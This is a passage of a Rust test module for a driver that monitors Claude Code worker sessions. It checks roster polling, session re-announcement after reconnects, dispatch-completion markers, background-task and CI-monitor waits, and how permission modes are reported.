            started: &'static [&'static str],
            gone: &'static [&'static str],
        }
        let cases = [
            Case {
                name: "first poll adopts every fleet job in listing order",
                roster: &[],
                jobs: vec![job("bbbb0002", |_| {}), job("aaaa0001", |_| {})],
                visible: &["bbbb0002", "aaaa0001"],
                foreign: &[],
                native_live: false,
                roster_busy: false,
                started: &["bbbb0002", "aaaa0001"],
                gone: &[],
            },
            Case {
                name: "spares and dying workers are not sessions",
                roster: &[],
                jobs: vec![
                    job("5a5a0001", |j| j.source = Some(SPARE_SOURCE.into())),
                    job("d1e00001", |j| j.dying = true),
                    job("cccc0003", |_| {}),
                ],
                visible: &["cccc0003"],
                foreign: &["5a5a0001"],
                native_live: false,
                roster_busy: false,
                started: &["cccc0003"],
                gone: &[],
            },
            Case {
                name: "a listed foreign job marks native activity",
                roster: &["eeee0005"],
                jobs: vec![job("eeee0005", |j| j.source = Some("cli".into()))],
                visible: &["eeee0005"],
                foreign: &["eeee0005"],
                native_live: true,
                roster_busy: false,
                started: &[],
                gone: &[],
            },
            Case {
                name: "known shorts missing from the listing are gone",
                roster: &["aaaa0001", "ffff0006"],
                jobs: vec![job("aaaa0001", |_| {})],
                visible: &["aaaa0001"],
                foreign: &[],
                native_live: false,
                roster_busy: false,
                started: &[],
                gone: &["ffff0006"],
            },
            Case {
                name: "a busy live worker marks the roster busy",
                roster: &["aaaa0001"],
                jobs: vec![job("aaaa0001", |j| j.tempo = Some("active".into()))],
                visible: &["aaaa0001"],
                foreign: &[],
                native_live: false,
                roster_busy: true,
                started: &[],
                gone: &[],
            },
            Case {
                name: "a dead worker never counts as busy",
                roster: &["aaaa0001"],
                jobs: vec![job("aaaa0001", |j| {
                    j.state = Some("working".into());
                    j.gone = true;
                })],
                visible: &["aaaa0001"],
                foreign: &[],
                native_live: false,
                roster_busy: false,
                started: &[],
                gone: &[],
            },
        ];
        for case in cases {
            let plan = plan_snapshot(case.jobs, &set(case.roster));
            let visible: Vec<&str> = plan.visible.iter().map(|j| j.short.as_str()).collect();
            assert_eq!(visible, case.visible, "{}: visible", case.name);
            assert_eq!(plan.now_shorts, set(case.visible), "{}: now_shorts", case.name);
            assert_eq!(plan.foreign_shorts, set(case.foreign), "{}: foreign", case.name);
            assert_eq!(plan.native_live, case.native_live, "{}: native_live", case.name);
            assert_eq!(plan.roster_busy, case.roster_busy, "{}: roster_busy", case.name);
            assert_eq!(plan.started, case.started, "{}: started", case.name);
            let mut gone = plan.gone;
            gone.sort();
            assert_eq!(gone, case.gone, "{}: gone", case.name);
        }
    }

    #[test]
    fn only_live_listed_spares_are_sighted_by_session_id() {
        let spare = |short: &str, edit: fn(&mut LiveSnapshot)| {
            job(short, |j| {
                j.source = Some(SPARE_SOURCE.into());
                edit(j);
            })
        };
        let plan = plan_snapshot(
            vec![
                spare("5a5a0001", |_| {}),
                spare("5a5a0002", |j| j.dying = true),
                spare("5a5a0003", |j| j.gone = true),
                spare("5a5a0004", |j| j.session_id = None),
                job("cccc0003", |_| {}),
            ],
            &set(&[]),
        );
        assert_eq!(plan.spare_sightings, ["5a5a0001-uuid"]);
        assert!(plan.visible.iter().all(|j| !j.short.starts_with("5a5a")));
    }

    #[tokio::test]
    async fn a_claimed_spare_listed_as_a_spare_keeps_its_child_alive() {
        let child = "c1a1med5-uuid";
        let watch = crate::childwatch::global().register_follow_up(child, "run the build");
        let (mut d, mut rx) = driver();
        let mut claimed = snap("c1a1med5", "working", None);
        claimed.source = Some(SPARE_SOURCE.into());
        d.apply_snapshot(vec![claimed]).await;
        assert!(rx.try_recv().is_err(), "a spare is still not a session row");
        let seen = watch.snapshot().unwrap();
        assert!(seen.process_alive(std::time::Instant::now()), "the claimed spare was not sighted");
        assert!(!seen.saw_events());
    }

    fn started(rx: &mut tokio::sync::mpsc::Receiver<AdapterEvent>) -> Vec<(String, SessionMeta)> {
        let mut out = Vec::new();
        while let Ok(evt) = rx.try_recv() {
            if let AdapterEvent::SessionStarted { local_id, meta } = evt {
                out.push((local_id, meta));
            }
        }
        out
    }

    /// A `SessionStarted` lost with a dropped WS must reach the server on the
    /// next connect edge: the job stays in `roster`, so discovery alone never
    /// re-announces it.
    #[tokio::test]
    async fn connect_edge_re_announces_listed_sessions_with_their_first_meta() {
        let (mut d, mut rx) = driver();
        d.fork_parent_by_short
            .lock()
            .unwrap()
            .insert("abcd1234".into(), ("parent-uuid".into(), "subagent"));
        d.apply_snapshot(vec![snap("abcd1234", "working", None)]).await;
        let first = started(&mut rx);
        assert_eq!(first.len(), 1);

        d.apply_snapshot(vec![snap("abcd1234", "working", None)]).await;
        assert!(started(&mut rx).is_empty(), "a listed job is announced once per discovery");

        d.reannounce_live().await;
        let again = started(&mut rx);
        assert_eq!(again.len(), 1, "the edge replays the registration");
        assert_eq!(again[0].0, first[0].0, "same local_id");
        assert_eq!(again[0].1.parent_local_id.as_deref(), Some("parent-uuid"));
        assert_eq!(again[0].1.extra["relation"], "subagent");

        d.apply_snapshot(vec![]).await;
        while rx.try_recv().is_ok() {}
        d.reannounce_live().await;
        assert!(started(&mut rx).is_empty(), "a reaped job is not re-announced");
    }

    fn statuses(rx: &mut tokio::sync::mpsc::Receiver<AdapterEvent>) -> Vec<Option<String>> {
        let mut out = Vec::new();
        while let Ok(evt) = rx.try_recv() {
            if let AdapterEvent::Status { tempo, .. } = evt {
                out.push(tempo);
            }
        }
        out
    }

    /// A Status lost with a dropped WS (the turn went idle mid-gap) is never
    /// re-sent by the deduped poll; the connect edge must force it once.
    #[tokio::test]
    async fn connect_edge_resends_the_current_status_once() {
        let (mut d, mut rx) = driver();
        let mut idle = snap("abcd1234", "done", None);
        idle.tempo = Some("idle".into());
        d.apply_snapshot(vec![idle.clone()]).await;
        assert_eq!(statuses(&mut rx), [Some("idle".to_owned())]);
        d.apply_snapshot(vec![idle.clone()]).await;
        assert!(statuses(&mut rx).is_empty(), "an unchanged poll is deduped");

        d.reannounce_live().await;
        assert_eq!(started(&mut rx).len(), 1);
        d.apply_snapshot(vec![idle.clone()]).await;
        assert_eq!(statuses(&mut rx), [Some("idle".to_owned())], "the edge re-sends it");
        d.apply_snapshot(vec![idle]).await;
        assert!(statuses(&mut rx).is_empty(), "only once per edge");
    }

    #[tokio::test]
    async fn a_finished_guard_less_dispatch_ends_completed_at_shutdown() {
        let (d, mut rx) = driver();
        let tmp = tempfile::tempdir().unwrap();
        let result = tmp.path().join("result.json");
        let sid = "abcd1234-5678-90ab-cdef-000000000000";

        d.end_finished_dispatch(&result, false).await;
        assert!(rx.try_recv().is_err(), "no dispatch, nothing to end");

        let settle = std::time::Duration::from_mins(1);
        *d.dispatch_done.lock().unwrap() =
            Some(DispatchDoneTracker::new(sid, &d.cfg.jobs_root, settle));
        d.end_finished_dispatch(&result, false).await;
        assert!(rx.try_recv().is_err(), "never worked, so not finished");

        let busy = d.dispatch_done.lock().unwrap().as_mut().unwrap().observe(true, Instant::now());
        assert!(!busy);
        d.end_finished_dispatch(&result, false).await;
        assert!(rx.try_recv().is_err(), "still working, no verdict");

        std::fs::write(&result, br#"{"task_id":"t","status":"success"}"#).unwrap();
        d.end_finished_dispatch(&result, true).await;
        assert!(rx.try_recv().is_err(), "a guarded session is the server's to complete");

        d.end_finished_dispatch(&result, false).await;
        match rx.try_recv() {
            Ok(AdapterEvent::SessionEnded { local_id, reason }) => {
                assert_eq!(local_id, sid);
                assert_eq!(reason, EndReason::Completed);
            }
            other => panic!("expected a completed end, got {other:?}"),
        }
    }

    #[tokio::test]
    async fn a_dispatch_that_settled_idle_ends_completed_without_a_verdict() {
        let (d, mut rx) = driver();
        let tmp = tempfile::tempdir().unwrap();
        let sid = "abcd1234-5678-90ab-cdef-000000000000";
        let settle = std::time::Duration::from_mins(1);
        let mut tracker = DispatchDoneTracker::new(sid, &d.cfg.jobs_root, settle);
        let start = Instant::now();
        assert!(!tracker.observe(true, start));
        assert!(!tracker.observe(false, start));
        assert!(tracker.observe(false, start + settle));
        *d.dispatch_done.lock().unwrap() = Some(tracker);

        d.end_finished_dispatch(&tmp.path().join("missing.json"), false).await;
        assert!(
            matches!(
                rx.try_recv(),
                Ok(AdapterEvent::SessionEnded { reason: EndReason::Completed, .. })
            ),
            "the dispatch_done marker is completion evidence on its own"
        );
    }

    fn dispatch_with_transcript(d: &mut Driver, lines: &[&str]) -> std::path::PathBuf {
        let sid = "abcd1234-5678-90ab-cdef-000000000000";
        *d.dispatch_done.lock().unwrap() =
            Some(DispatchDoneTracker::new(sid, &d.cfg.jobs_root, std::time::Duration::ZERO));
        std::fs::create_dir_all(&d.cfg.projects_root).unwrap();
        let path = d.cfg.projects_root.join(format!("{sid}.jsonl"));
        std::fs::write(&path, format!("{}\n", lines.join("\n"))).unwrap();
        d.transcript_locations.insert(
            "abcd1234".into(),
            TranscriptLocation {
                path,
                local_id: sid.into(),
                cwd: "/tmp".into(),
                offset_key: sid.into(),
            },
        );
        d.cfg.jobs_root.join("abcd1234/dispatch_done")
    }

    #[tokio::test]
    async fn a_restart_by_claude_that_takes_back_a_freer_mode_is_explained() {
        let root = tempfile::tempdir().unwrap();
        let _root = super::super::settings::ConfigRootOverride::set(root.path());
        let (mut d, mut rx) = driver();
        let sid = "abcd1234-5678-90ab-cdef-000000000000";
        dispatch_with_transcript(&mut d, &[r#"{"type":"user","permissionMode":"acceptEdits"}"#]);
        let settings = json!({
            "env": {"CCTUI_SESSION_ID": sid}, "permissions": {"defaultMode": "default"},
        });
        std::fs::write(root.path().join("hook-settings-abcd1234.json"), settings.to_string())
            .unwrap();
        let mut job = snap("abcd1234", "working", None);
        job.started_at = Some(5);
        for (attempt, said) in [(1, false), (1, false), (2, true), (2, false)] {
            job.attempt = Some(attempt);
            d.keep_restart_mode(&job, sid).await;
            let text = match rx.try_recv() {
                Ok(AdapterEvent::Message { payload, .. }) => payload["text"].to_string(),
                _ => String::new(),
            };
            assert_eq!(text.contains("asks for permission again"), said, "attempt {attempt}");
        }
    }

    #[tokio::test]
    async fn a_whip_session_is_reported_as_whip_and_leaves_it_with_its_mode() {
        use cctui_proto::adapter::PermissionMode;
        let own = |mode: &str| format!(r#"{{"type":"permission-mode","permissionMode":"{mode}"}}"#);
        let on_a_turn = |mode: &str| {
            format!(
                r#"{{"type":"user","permissionMode":"{mode}","message":{{"role":"user","content":"x"}}}}"#
            )
        };
        for (launched, reported, want) in [
            ("whip", "bypassPermissions", PermissionMode::Whip),
            ("whip", "default", PermissionMode::Ask),
            ("yolo", "bypassPermissions", PermissionMode::Yolo),
            ("ask", "auto", PermissionMode::Auto),
        ]
        .iter()
        .flat_map(|&(launched, reported, want)| {
            [(launched, own(reported), want), (launched, on_a_turn(reported), want)]
        }) {
            let (mut d, mut rx) = driver();
            dispatch_with_transcript(&mut d, &[&reported]);
            let sid = "abcd1234-5678-90ab-cdef-000000000000";
            d.short_by_session.insert(sid.into(), "abcd1234".into());
            d.spawn_permission_mode.lock().unwrap().insert("abcd1234".into(), launched.into());
            d.tail_transcripts().await;
            let mut modes = Vec::new();
            while let Ok(evt) = rx.try_recv() {
                if let AdapterEvent::Status { permission_mode: Some(mode), .. } = evt {
                    modes.push(mode);
                }
            }
            assert_eq!(modes, [want], "{launched} reported as {reported}");
        }
    }

    const PROMPT: &str =
        r#"{"type":"user","message":{"role":"user","content":"What is 17 times 23?"}}"#;

    #[tokio::test]
    async fn a_dispatch_answered_before_any_busy_poll_settles_and_ends_completed() {
        let (mut d, mut rx) = driver();
        let answer = r#"{"type":"assistant","message":{"role":"assistant","content":[{"type":"text","text":"391"}]}}"#;
        let marker = dispatch_with_transcript(&mut d, &[PROMPT, answer]);
        let mut idle = snap("abcd1234", "done", None);
        idle.tempo = Some("idle".into());

        d.tail_transcripts().await;
        d.tick_dispatch_done(std::slice::from_ref(&idle));
        d.tick_dispatch_done(std::slice::from_ref(&idle));
        assert!(marker.exists(), "the reply is evidence of work, so settled idle marks it done");

        while rx.try_recv().is_ok() {}
        d.end_finished_dispatch(Path::new("/nonexistent/result.json"), false).await;
        assert!(matches!(
            rx.try_recv(),
            Ok(AdapterEvent::SessionEnded { reason: EndReason::Completed, .. })
        ));
    }

    /// The stranded-worker shape: the answer landed and the turn is idle, but
    /// claude's self-reported job `state` still reads `working`.
    #[tokio::test]
    async fn a_dispatch_idle_under_a_stale_working_label_settles_and_ends_completed() {
        let (mut d, mut rx) = driver();
        let answer = r#"{"type":"assistant","message":{"role":"assistant","content":[{"type":"text","text":"5.57.2"}]}}"#;
        let marker = dispatch_with_transcript(&mut d, &[PROMPT, answer]);
        let mut idle = snap("abcd1234", "working", None);
        idle.tempo = Some("idle".into());

        d.tail_transcripts().await;
        d.tick_dispatch_done(std::slice::from_ref(&idle));
        d.tick_dispatch_done(std::slice::from_ref(&idle));
        assert!(marker.exists(), "an idle tempo settles the turn whatever the label says");

        while rx.try_recv().is_ok() {}
        d.end_finished_dispatch(Path::new("/nonexistent/result.json"), false).await;
        assert!(matches!(
            rx.try_recv(),
            Ok(AdapterEvent::SessionEnded { reason: EndReason::Completed, .. })
        ));
    }

    /// An idle turn waiting on a backgrounded command is not finished: the
    /// command is still working, so the marker holds until it is notified.
    #[tokio::test]
    async fn a_dispatch_waiting_on_a_background_task_is_not_finished_until_notified() {
        let (mut d, _rx) = driver();
        let sid = "abcd1234-5678-90ab-cdef-000000000000";
        let tool = r#"{"type":"assistant","message":{"role":"assistant","content":[{"type":"tool_use","id":"toolu_1","name":"Bash","input":{"command":"make test","run_in_background":true}}]}}"#;
        let started = r#"{"type":"user","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"toolu_1","content":"Command running in background with ID: bg1. Output is being written to: /nonexistent/bg1.output"}]},"toolUseResult":{"backgroundTaskId":"bg1"}}"#;
        let marker = dispatch_with_transcript(&mut d, &[PROMPT, tool, started]);
        let ten_min = std::time::Duration::from_mins(10);
        *d.stuck_turn.lock().unwrap() = Some(
            crate::adapters::claude_code::stuck_turn::StuckTurnWatchdog::new(sid, ten_min, ten_min),
        );
        let mut idle = snap("abcd1234", "working", None);
        idle.tempo = Some("idle".into());

        d.tail_transcripts().await;
        d.tick_stuck_turn(std::slice::from_ref(&idle)).await;
        for _ in 0..3 {
            d.tick_dispatch_done(std::slice::from_ref(&idle));
        }
        assert!(!marker.exists(), "an outstanding background task holds the marker");

        let path = d.transcript_locations["abcd1234"].path.clone();
        let notified = r#"{"type":"user","message":{"role":"user","content":"<task-notification><task-id>bg1</task-id><status>completed</status></task-notification>"}}"#;
        let mut file = std::fs::OpenOptions::new().append(true).open(&path).unwrap();
        std::io::Write::write_all(&mut file, format!("{notified}\n").as_bytes()).unwrap();
        d.tick_stuck_turn(std::slice::from_ref(&idle)).await;
        d.tail_transcripts().await;
        d.tick_dispatch_done(std::slice::from_ref(&idle));
        d.tick_dispatch_done(std::slice::from_ref(&idle));
        assert!(marker.exists(), "settles once the task is notified and the turn stays idle");
    }

    #[tokio::test]
    async fn a_dispatch_watching_ci_with_a_monitor_holds_until_the_stream_ends() {
        let (mut d, _rx) = driver();
        let sid = "abcd1234-5678-90ab-cdef-000000000000";
        let tool = r#"{"type":"assistant","message":{"role":"assistant","content":[{"type":"tool_use","id":"toolu_m","name":"Monitor","input":{"command":"gh pr checks 7 --watch","description":"PR CI"}}]}}"#;
        let started = r#"{"type":"user","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"toolu_m","content":"Monitor started (task bmon1x, expires in 30m unless the source ends first). You will be notified on each event."}]},"toolUseResult":{"taskId":"bmon1x","timeoutMs":1800000,"persistent":false}}"#;
        let marker = dispatch_with_transcript(&mut d, &[PROMPT, tool, started]);
        let ten_min = std::time::Duration::from_mins(10);
        *d.stuck_turn.lock().unwrap() = Some(
            crate::adapters::claude_code::stuck_turn::StuckTurnWatchdog::new(sid, ten_min, ten_min),
        );
        let mut idle = snap("abcd1234", "working", None);
        idle.tempo = Some("idle".into());
        let path = d.transcript_locations["abcd1234"].path.clone();
        let append = |line: &str| {
            let mut file = std::fs::OpenOptions::new().append(true).open(&path).unwrap();
            std::io::Write::write_all(&mut file, format!("{line}\n").as_bytes()).unwrap();
        };

        d.tail_transcripts().await;
        d.tick_stuck_turn(std::slice::from_ref(&idle)).await;
        for _ in 0..3 {
            d.tick_dispatch_done(std::slice::from_ref(&idle));
        }
        assert!(!marker.exists(), "a live Monitor holds the marker past the turn end");

        append(
            r#"{"type":"queue-operation","operation":"enqueue","content":"<task-notification>\n<task-id>bmon1x</task-id>\n<summary>Monitor event: \"PR CI\"</summary>\n<event>build pending</event>\n</task-notification>"}"#,
        );
        d.tick_stuck_turn(std::slice::from_ref(&idle)).await;
        d.tail_transcripts().await;
        for _ in 0..3 {
            d.tick_dispatch_done(std::slice::from_ref(&idle));
        }
        assert!(!marker.exists(), "a Monitor event notice does not end the watch");

        append(
            r#"{"type":"queue-operation","operation":"enqueue","content":"<task-notification>\n<task-id>bmon1x</task-id>\n<status>completed</status>\n<summary>Monitor \"PR CI\" stream ended</summary>\n</task-notification>"}"#,
        );
        d.tick_stuck_turn(std::slice::from_ref(&idle)).await;
        d.tail_transcripts().await;
        d.tick_dispatch_done(std::slice::from_ref(&idle));
        d.tick_dispatch_done(std::slice::from_ref(&idle));
        assert!(marker.exists(), "settles once the Monitor stream ended");
    }

    /// The first poll comes before the server's marks. It lists the session, but
    /// reads neither its transcript nor a subagent's until they are here.
    #[tokio::test]
    async fn a_poll_before_the_marks_reads_no_transcript() {
        let (mut d, mut rx) = driver();
        let agent = "a0c0ffee000000007";
        let (stored, fresh) = (text_line("stored"), text_line("not stored yet"));
        write_main_transcript(&d, "abcd1234", &[&stored, &fresh]);
        write_subagent(&d, "abcd1234", agent, &[&stored, &fresh]);
        let mark = u64::try_from(stored.len() + 1).unwrap();
        d.marks_awaited = Some(Instant::now() + super::super::MARKS_GRACE);

        let (mut listed, mut read) = (false, Vec::new());
        d.apply_snapshot(vec![snap("abcd1234", "working", None)]).await;
        while let Ok(event) = rx.try_recv() {
            match event {
                AdapterEvent::SessionStarted { local_id, .. } => listed |= local_id != agent,
                AdapterEvent::Message { payload, .. } => read.push(payload),
                _ => {}
            }
        }
        assert!(listed, "the session is known, so commands reach it");
        assert!(read.is_empty(), "{read:?}");

        d.apply_resume_marks(vec![("abcd1234-uuid".to_owned(), mark), (agent.to_owned(), mark)])
            .await;
        d.apply_snapshot(vec![snap("abcd1234", "working", None)]).await;
        assert_eq!(drain_messages(&mut rx), ["not stored yet", "not stored yet"]);
    }

    #[tokio::test]
    async fn marks_for_other_sessions_end_the_wait_and_so_does_time() {
        let (mut d, _rx) = driver();
        assert!(!d.awaits_marks(), "a driver without a server waits for nothing");
        d.marks_awaited = Some(Instant::now() + super::super::MARKS_GRACE);
        assert!(d.awaits_marks());
        d.apply_resume_marks(vec![("another".to_owned(), 7)]).await;
        assert!(!d.awaits_marks());
        d.marks_awaited = Instant::now().checked_sub(Duration::from_millis(1));
        assert!(!d.awaits_marks(), "a server without a mark sends none");
    }

    #[tokio::test]
    async fn a_dispatch_with_only_its_prompt_is_not_finished() {
        let (mut d, mut rx) = driver();
        let marker = dispatch_with_transcript(&mut d, &[PROMPT]);
        let mut idle = snap("abcd1234", "done", None);
        idle.tempo = Some("idle".into());

        d.tail_transcripts().await;
        for _ in 0..3 {
            d.tick_dispatch_done(std::slice::from_ref(&idle));
        }
        assert!(!marker.exists(), "a cold start that has not answered yet is not done");
        while rx.try_recv().is_ok() {}
        d.end_finished_dispatch(Path::new("/nonexistent/result.json"), false).await;
        assert!(rx.try_recv().is_err());
    }

    #[tokio::test]
    async fn a_dispatch_blocked_on_a_permission_after_replying_is_not_finished() {
        let (mut d, _rx) = driver();
        let tool = r#"{"type":"assistant","message":{"role":"assistant","content":[{"type":"tool_use","id":"toolu_1","name":"Bash","input":{"command":"ls"}}]}}"#;
        let marker = dispatch_with_transcript(&mut d, &[PROMPT, tool]);
        let mut blocked = snap("abcd1234", "done", None);
        blocked.tempo = Some("blocked".into());
        blocked.needs = Some("approve Bash: ls".into());

        d.tail_transcripts().await;
        for _ in 0..3 {
            d.tick_dispatch_done(std::slice::from_ref(&blocked));
        }
        assert!(!marker.exists());
    }

    #[tokio::test]
    async fn a_dispatch_whose_marker_the_roster_wrote_ends_completed_when_the_driver_stops() {
        let (d, mut rx) = driver();
        let sid = "abcd1234-5678-90ab-cdef-000000000000";
        *d.dispatch_done.lock().unwrap() =
            Some(DispatchDoneTracker::new(sid, &d.cfg.jobs_root, std::time::Duration::ZERO));
        d.tick_dispatch_done(&[snap("abcd1234", "working", None)]);
        let mut idle = snap("abcd1234", "done", None);
        idle.tempo = Some("idle".into());
        d.tick_dispatch_done(&[idle]);
        assert!(d.cfg.jobs_root.join("abcd1234/dispatch_done").exists(), "marker written");

        d.shutdown.cancel();
        tokio::time::timeout(std::time::Duration::from_secs(10), d.run())
            .await
            .expect("the driver returns on shutdown")
            .unwrap();
        let mut ended = Vec::new();
        while let Ok(event) = rx.try_recv() {
            if let AdapterEvent::SessionEnded { local_id, reason } = event {
                ended.push((local_id, reason));
            }
        }
        assert_eq!(ended, vec![(sid.to_owned(), EndReason::Completed)]);
    }

    /// A session folder whose `open()` blocks: the git read never returns
    /// until the test releases it.
    #[tokio::test]
    async fn a_blocked_git_read_leaves_the_poll_and_publishes_no_branch() {
        use std::sync::atomic::{AtomicUsize, Ordering};

        let (mut d, mut rx) = driver();
        let (release, blocked) = std::sync::mpsc::channel::<()>();
        let blocked = std::sync::Mutex::new(blocked);
        let reads = std::sync::Arc::new(AtomicUsize::new(0));
        let counted = reads.clone();
        d.git_meta = crate::git::GitMetaCache::with_reader(
            move |_| {
                counted.fetch_add(1, Ordering::SeqCst);
                let _ = blocked.lock().unwrap().recv();
                crate::git::GitMeta { branch: Some("main".into()), remote: None }
            },
            Duration::from_millis(200),
        );
        let started = |evt: AdapterEvent| match evt {
            AdapterEvent::SessionStarted { meta, .. } => Some(meta.extra),
            _ => None,
        };

        for short in ["aaaa1111", "bbbb2222"] {
            tokio::time::timeout(
                Duration::from_secs(2),
                d.apply_snapshot(vec![snap(short, "working", None)]),
            )
            .await
            .expect("the poll completes while the git read is blocked");
            let extra = loop {
                if let Some(extra) = started(rx.recv().await.unwrap()) {
                    break extra;
                }
            };
            assert_eq!(extra["short"], short);
            assert!(extra.get("git_branch").is_none(), "{extra}");
        }
        assert_eq!(reads.load(Ordering::SeqCst), 1, "a stuck folder is not read again per poll");
        drop(release);
    }
}
